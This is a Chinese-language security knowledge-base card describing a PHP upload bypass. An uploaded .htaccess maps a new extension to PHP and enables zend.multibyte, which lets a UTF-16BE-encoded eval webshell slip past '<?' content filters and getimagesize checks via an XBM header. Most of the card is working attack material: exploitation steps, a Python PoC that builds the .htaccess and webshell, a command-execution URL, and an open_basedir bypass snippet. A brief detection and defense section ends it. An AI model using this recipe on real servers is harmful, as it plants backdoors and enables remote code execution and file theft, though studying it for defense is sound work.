---
id: web-php-rce-htaccess-utf16be-zend-multibyte-xbm-upload-webshell
title: 上传 .htaccess 新增 PHP 解析后缀并开 zend.multibyte/zend.detect_unicode：UTF-16BE 编码的 PHP 马绕过 `<?` 内容扫描，配 XBM
type: scenario
domain: web
path: web/php/rce
technique: htaccess-addtype-zend-multibyte-utf16be-webshell
tags:
- php
- htaccess
- file-upload
- utf-16be
- zend-multibyte
- waf-bypass
- webshell
- getimagesize
- xbm
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:50:46+08:00'
  notes: 已对照原文与图 10-18 核对：.htaccess AddType .south + php_value zend.multibyte/zend.detect_unicode、UTF-16BE 编码 webshell.south、SIZE_HEADER XBM 头写法均与原文脚本一致；XBM 头用途为卡内推断（原文未解释）；无 sources 字段；未实机复现。
url: /docs/web/php/rce/web-php-rce-htaccess-utf16be-zend-multibyte-xbm-upload-webshell/
draft: false
kb_aliases:
- .htaccess UTF-16BE webshell
- zend.multibyte 上传绕过
- zend.detect_unicode
- UTF-16 编码 PHP 免杀
- XBM
- .htaccess AddType 新后缀
---

## 一句话结论

上传接口允许落盘 `.htaccess` 时，可写入 `AddType application/x-httpd-php .south` + `php_value zend.multibyte 1` + `php_value zend.detect_unicode 1`，再把 `<?php eval($_GET['cmd']); ?>` 以 UTF-16BE 编码上传为 `webshell.south`：原始字节流中不存在明文 `<?`，按文本匹配 `<?` 的上传内容过滤失效；而 PHP 在 multibyte 模式 + Unicode 自动检测下会按 UTF-16 解码后词法分析，脚本照常执行。文件上再加 `#define width 1337` / `#define height 1337`（XBM 图片头）可通过基于 `getimagesize()` 的图片校验。

## 原理

- **.htaccess 注入解析规则**：Apache + mod_php 且 `AllowOverride` 允许 `FileInfo`/`Options` 时，上传目录里的 `.htaccess` 生效：`AddType application/x-httpd-php .south` 把新后缀 `.south` 交给 PHP 解析；`php_value` 设置 `PHP_INI_PERDIR` 级配置。
- **zend.multibyte + zend.detect_unicode**：`zend.multibyte=1` 让 Zend 词法分析器支持非 ASCII 兼容的多字节编码脚本，`zend.detect_unicode=1` 允许自动检测脚本编码（UTF-16/UTF-32 等）；`zend.multibyte` 属于 `PHP_INI_PERDIR`，不能 `ini_set`，只能写在 `php.ini`/`.htaccess`/`.user.ini`，正好可由上传的 `.htaccess` 打开。该配置在 PHP 7 及之前存在，PHP 8 已移除。
- **UTF-16BE 绕过 `<?` 文本过滤**：`<?php ... ?>` 逐字节编码为 UTF-16BE 后每个 ASCII 字符变成 `\x00 X`（`<`→`00 3C`、`?`→`00 3F`），原始字节流中不再出现连续的 `<?`，`preg_match('/<\?/')`、`mb_strpos($data,'<?')`、`strpos` 之类按文本扫描的内容过滤全部失效；Zend 在 multibyte 模式下按 UTF-16 解码整个脚本后再解析，PHP 代码正常执行。
- **XBM 头过 getimagesize**：PHP 的 `getimagesize()` 把以 `#define width ...` / `#define height ...` 开头的文件识别为 `IMAGETYPE_XBM` 图片，返回合法的 type/size。原文脚本把 `\n\n#define width 1337\n#define height 1337\n\n` 放在 `.htaccess` 开头、放在 UTF-16BE 脚本之后（原文未解释该头用途，按其结构即 XBM 头，推断用于过上传时的图片类型校验；若校验函数是 `exif_imagetype` 则需按实际实现确认）。
- **组合效果**：上传侧看到的是“非 PHP 后缀 + 内容不含 `<?` + 能通过图片校验”的文件，实际被 Apache/PHP 当代码执行。

## 触发条件

- Apache 使用 mod_php，`AllowOverride` 允许 `FileInfo`/`Options`（上传目录 `.htaccess` 生效）；Nginx 无 `.htaccess` 时改走 `.user.ini` 同思路。
- 上传接口不做扩展名白名单（或放行 `.htaccess` 与未知后缀如 `.south`），且只按 `<?` 文本扫描 / `getimagesize` 等弱校验文件内容。
- PHP 7.x 或更早（`zend.multibyte` 在 PHP 8 已移除）；上传目录可被 Web 访问或路径可预测。

## 利用步骤

1. 上传 `.htaccess`：XBM 头 + `AddType application/x-httpd-php .south` + `php_value zend.multibyte 1` + `php_value zend.detect_unicode 1`（+ `php_value display_errors 1`）。
2. 将 `<?php eval($_GET['cmd']); die(); ?>` 用 UTF-16BE 编码写入 `webshell.south`，文件尾附 XBM 头，上传。
3. 访问 `http://target/<上传目录>/webshell.south?cmd=id`，由 PHP 执行并回显。

## PoC

```python
SIZE_HEADER = b"\n\n#define width 1337\n#define height 1337\n\n"

def generate_php_file(filename, script):
    with open(filename, 'wb') as f:
        f.write(script.encode('utf-16be'))   # 原始字节中无明文 '<' '?'
        f.write(SIZE_HEADER)

def generate_htacess():
    with open('.htaccess', 'wb') as f:
        f.write(SIZE_HEADER)
        f.write(b'AddType application/x-httpd-php .south\n')
        f.write(b'php_value zend.multibyte 1\n')
        f.write(b'php_value zend.detect_unicode 1\n')
        f.write(b'php_value display_errors 1\n')

generate_htacess()
generate_php_file("webshell.south", "<?php eval($_GET['cmd']); die(); ?>")
```

上传后在 webshell 内可用 `mkdir("/tmp/f");chdir('/tmp/f/');ini_set('open_basedir','..');chdir('..');chdir('..');ini_set('open_basedir','/');readfile(...)` 放宽 open_basedir 读目标文件（见关联卡）。

## 变体与关联

- Nginx + PHP-FPM 不支持 `.htaccess` 时，用 `.user.ini` 写 `auto_prepend_file` 预包含图片马：[[web-generic-file-upload-user-ini-gif89a-script-longtag-auto-prepend]]、[[web-php-file-inclusion-user-ini-auto-prepend-rce]]。
- `.htaccess` 让任意后缀按 PHP 解析的其它写法：[[web-generic-file-upload-htaccess-handler-override]]、[[web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions]]。
- 同样借 `zend.multibyte` 用 HTML 实体 / UTF-7 编码绕文本扫描：[[web-php-rce-webshell-simulated-taint-eval-differential]]、[[web-php-file-inclusion-error-log-utf7-include-execute]]。
- webshell 后遇到 open_basedir 限制：`chdir()+ini_set('open_basedir','..')` 窄化绕过见 [[web-php-open-basedir-bypass-classic-methods]]。

## 检测与防御

- 检测：上传目录出现 `.htaccess`/`.user.ini`/未知扩展名脚本；`.htaccess` 含 `AddType ... php`、`php_value zend.multibyte`、`php_value`；文件以 `#define width` 开头的 XBM 伪图片；PHP 从非 `.php` 后缀文件执行代码。
- 防御：上传目录 `AllowOverride None` 禁止 `.htaccess` 生效；扩展名白名单 + 重命名落盘；内容检查先按 UTF-16/UTF-32/GBK 等编码解码再匹配代码特征；关闭 `zend.multibyte`；上传目录禁用 PHP 解析。
